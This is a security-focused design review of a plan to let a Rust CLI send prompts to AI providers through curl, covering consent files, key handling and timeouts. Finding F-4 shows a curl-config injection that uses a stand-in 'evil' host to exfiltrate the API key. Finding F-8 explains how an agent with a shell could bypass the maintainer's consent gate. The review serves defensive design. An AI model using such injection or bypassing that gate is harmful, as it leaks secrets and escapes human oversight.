# Devil's Advocate Review: ST-30 plan, iteration 1

- Inputs: `04_plan.md` v1, `02_specs.md`, `01_story.md`, `03_archi.md`, `.ctdd/cadre/` (US-4, RG-4.2 to 4.5, CONFLIT-16, AMB-13, F-32, F-41, F-49), `crates/core/src/{ai,catalog,module}.rs`, `crates/cli/src/{main,call,store,modules}.rs`, `crates/cli/src/wiring/fake.rs`, `crates/cli/tests/{conformance,network,mcp}.rs`, `Cargo.lock`, `docs/decisions/ST-01-dependencies.md`, `scripts/lib/graph.py`.
- Date: 2026-12-07. Read by the planning session itself: not an independent read (light-cycle note); the findings below come from reading the code named, not from the specs' own claims.

## Overall verdict
**PASSE AVEC RÉSERVES.** The shape holds: the port is implemented without touching the core, authorization is a file the surfaces cannot write, and the rule that matters (`permitted`) is a pure function. The reserves are one blocking gap the sheet does not see (no HTTP client exists), two places where the sheet's wording would reopen the hole F-41 closed, and several mechanical traps of calling an external process with a secret.

## Findings

### [BLOQUANT] F-1: there is no HTTP client in the repository
- **Axis**: Dependencies · **Source**: `Cargo.lock` (no `reqwest`, `ureq`, `hyper`, `rustls`); `ST-01-dependencies.md` ("declared only when used", `reqwest` removed on 2026-11-05; `reqwest` 0.13 with rustls pulls `aws-lc-rs`, which compiles C); `CONTRIBUTING.md` ("a new shared dependency is a foundation amendment"); `arbitre-sources` (calls `gh` and `git`) · **Tasks**: T-3.
- **Description**: the sheet says "the crate `arbitre-ai` is born" and speaks of providers, never of how a request leaves the machine. The only declared client needs an async runtime and a C build, and a new dependency is an amendment needing Quentin's label.
- **Resolution**: default of A-1: call the system `curl` as the sources call `gh`; no dependency, so no amendment; the wire layer is independent of the runner, so an in-process client (needed by ST-19 anyway) replaces only `adapter.rs`. The choice goes to Quentin first; options b and c change T-3 and add a prior PR.

### [MAJEUR] F-2: "local" must be a property of the destination, not of a label or a stored flag
- **Axis**: Security · **Source**: cadre F-41; sheet ("un modèle local n'en a pas besoin") · **Tasks**: T-1, T-4.
- **Description**: a stored provider name `local` with a configurable endpoint exempts a call from the consent; if the endpoint can be anything, `local` is a consent bypass. The cadre asked this to be closed "in the criteria of ST-30, before ST-31 opens".
- **Resolution**: AC-4.5 and RG-ST30-1/3: the exemption is "the endpoint host is the loopback", checked at `ai use` **and** at every call (a hand-edited file is not trusted); remote endpoints are constants; the setting is not a catalogue action (AC-1.4). Host parsing is adversarial-tested (case 3, userinfo and suffix tricks, a property over random labels). The decision table of `permitted` is exhaustive (T-1).

### [MAJEUR] F-3: the key must not be on a command line
- **Axis**: Security · **Source**: any process list shows `argv` (`ps`, `/proc`); `curl -H "x-api-key: ..."` is the obvious call · **Tasks**: T-2, T-3.
- **Resolution**: RG-ST30-7: URL, headers and body go in a curl config on standard input (`--config -`); a shim `curl` in a test (`ARBITRE_CURL`, `test-actions`) records argv and stdin: the key must be absent from the first (case 29). The key also never enters an error or log (INV-ST30-4); provider error bodies are not surfaced (they can echo the request).

### [MAJEUR] F-4: a curl config is a second language: the prompt can inject options
- **Axis**: Security and integrity · **Source**: RG-ST30-7 · **Tasks**: T-2.
- **Description**: the prompt (diff excerpts: attacker-chosen text, since the PR is written by an agent) ends up in `data = "..."`. An unescaped quote and newline lets the text add `url = "http://evil"` or `output = "/home/.../x"` lines, which is a write of an arbitrary file and an exfiltration route, with the key in the same config.
- **Resolution**: the body is JSON (control characters already escaped by JSON, so no raw newline), then `\` and `"` are escaped; any other control character in a value is refused. Tested with a config parser over adversarial values including `x"\ndata = "evil` (case 18, wrong case: no escaping fails it). Option for later: write the body to a 0600 temporary file and pass `--data-binary @file` (adds a file, a cleanup and a race; not needed while the body is JSON).

### [MAJEUR] F-5: redirects and proxies can carry code or the key elsewhere
- **Axis**: Security · **Source**: curl defaults (a 3xx is not followed without `-L`, but `http_proxy` variables route `127.0.0.1` through a proxy; `https` may fall back across protocols) · **Tasks**: T-3.
- **Resolution**: never `-L`; `--proto =https` for remote, `=http,https` for local; `--noproxy '*'` for local, so a loopback call never leaves the machine through a configured proxy. Remote calls honour the proxy variables on purpose (this is how the observer sees them). A stub answering 302 is not followed (T-3).

### [MAJEUR] F-6: a developer's real consent must never be read by a test
- **Axis**: Reliability · **Source**: `conformance.rs` `check_6_network_open` runs every network-declared action against the open observer; the device directory defaults to the user's data directory · **Tasks**: T-3, T-4, T-5.
- **Description**: a maintainer who ran `arbitre ai consent claude` and exports a key would, on running the test suite, have conformance send a prompt to the real provider through the observer (open mode forwards).
- **Resolution**: RG-ST30-9: under `test-actions`, no `ARBITRE_AI_DIR` means no device directory and `NotConfigured`; the adapter also starts no process before `permitted` and the key (shim counter 0, T-3). The ignored live test sets its own directory.

### [MAJEUR] F-7: the consent file is the whole barrier: write it atomically, read it per call, trust only a regular file
- **Axis**: Security and integrity · **Source**: AC-4.3, F-32 · **Tasks**: T-1.
- **Description**: a torn write could read back as a different provider; a cached read would survive a revoke; a symlink at the path could point at attacker content.
- **Resolution**: temporary file plus rename, 0600 / 0700; read at every call; a non-regular file reads as absent; a body that does not decode (case 10) is absent. A killed writer leaves the previous state (T-1 test).

### [MAJEUR] F-8: the terminal gate does not stop an agent that has a shell (cadre F-49)
- **Axis**: Security · **Source**: cadre F-49; sheet's "limite assumée" · **Tasks**: T-4, T-6.
- **Description**: an agent with a shell (the main MCP client has one) can run `arbitre ai consent claude` under a pseudo-terminal and type the provider name: the gesture CONFLIT-16 reserves to the maintainer. It can equally run `curl`, `cat` the source and post it itself; the consent cannot be stronger than the user's own account.
- **Resolution**: kept as an assumed, written limit (AC-4.8, docs). Two cheap strengthenings are in the specs: the typed answer is the **provider name**, not `y` (a scripted `yes` does not pass), and consent is per provider and replaces the previous. A real strengthening is a decision for Quentin: consent through the pilot route behind the presence window (WebAuthn, ST-36), which an agent cannot satisfy (A-5, option b). Note the test of the terminal gate itself can only prove the refusal without a terminal in CI (T-4 says so).

### [MAJEUR] F-9: the first word `ai` can shadow a module
- **Axis**: Coherence · **Source**: `main.rs` (first word tested before the catalogue); `catalog.rs` `RESERVED_WORDS = ["memory","item","serve","mcp"]` is core and frozen (so `status-line` is not in it either) · **Tasks**: T-4.
- **Description**: a future module whose id is `ai` would be unreachable from the CLI.
- **Resolution**: INV-ST30-1 and a cli test that `modules::ids` never contains `ai`; the reservation is written in `CONTRIBUTING.md` beside `mcp`, `serve`, `status-line` (the ST-43 precedent).

### [MAJEUR] F-10: the port's errors carry no message, but the sheet asks for one that names the command
- **Axis**: Coherence · **Source**: `ai.rs` (`AiError` is `Copy`, four unit variants; the `ActionError` text is frozen: `ai not configured`) vs sheet ("avec un message qui renvoie à la commande") · **Tasks**: T-4.
- **Description**: the adapter cannot return the reason; a consumer that does `AiError::into()` shows `ai not configured` and nothing else, not even whether the cause is the consent or the key.
- **Resolution**: RG-ST30-9: `wiring::ai::error(AiError) -> ActionError` keeps the frozen id and builds the message from the current state (no settings / no consent for `<p>` / no key in `<VAR>`) and names `arbitre ai use` or `arbitre ai consent <p>`. ST-31 and ST-32 must call it (a line to carry in their briefs). Test: case 24's error message names the command.

### [MINEUR] F-11: adding an action to the fake module can break tests that list its actions exactly
- **Axis**: Reliability · **Source**: `tests/mcp.rs`, `tests/modules.rs` reference the fake actions; `conformance.rs` runs every action of every toggleable module in every subset (check 5) · **Tasks**: T-5.
- **Resolution**: T-5 greps and updates the exact lists; check 5 compares the full and the partial catalogue for the new action (both `ai_not_configured`), so it holds; `fake-a.ask` writes nothing (checks 3 and 4). Alternative if the list edits sprawl: a third fake instance `fake-ai`; not taken, it multiplies the subsets (`2^n`).

### [MINEUR] F-12: "no automatic call" needs a test, not an assertion
- **Axis**: Completeness · **Source**: sheet ("aucun appel automatique"), PROP-2, RG-1.2 · **Tasks**: T-5.
- **Resolution**: case 30: consent, settings and key all present; `module list`, `tools/list`, `fake-a.get` run; the shim and the observer see nothing. Guards against a future "warm up the provider" or "check the key at start" being added.

### [MINEUR] F-13: the vendors' wire formats are assumed from documentation
- **Axis**: Completeness · **Source**: H-2 · **Tasks**: T-5.
- **Description**: the stubs speak the format the code assumes, so they cannot catch a wrong header or field name for Anthropic, OpenAI or Mistral.
- **Resolution**: one `#[ignore = "ST-30: needs a real key; run by hand"]` live test per wire format (`claude`, `gpt` or `mistral`), run once by hand before ST-31 opens and noted in the PR; until then the PR says "wire formats not verified against a live service". The `Mistral` endpoint is checked in the same run.

### [MINEUR] F-14: timeouts need a ceiling and the parent must enforce it
- **Axis**: Reliability · **Source**: AMB-13, RG-4.5 · **Tasks**: T-3.
- **Description**: `--max-time` bounds the transfer; a hung DNS or a process that ignores it would hang the action (and `block_on` is single-thread).
- **Resolution**: RG-ST30-7: the parent kills the process at `timeout_ms + 2 s`; the sleeping-stub test asserts the return time. Cap and default in A-7.

## Axes without a finding
- **Authorization of the consent command**: no catalogue entry, so `pilot_only`, `check_pilot` and the conformance parity check do not apply; INV-ST30-1 and case 31 cover its absence from every surface.
- **Crate boundaries**: `arbitre-ai` -> `arbitre-core` is already in `graph.py`; `reqwest` and `keyring` stay out of the browser list; no `scripts/` change.
- **Frozen contract**: no schema, id or type change (the four `ai_*` ids exist).

## Recommendation
Go to phase 6 after Quentin's answer on A-1 (it fixes T-3) and a read of A-2 and A-5 (they decide how much the consent protects). The other defaults are reversible by one constant or one file.
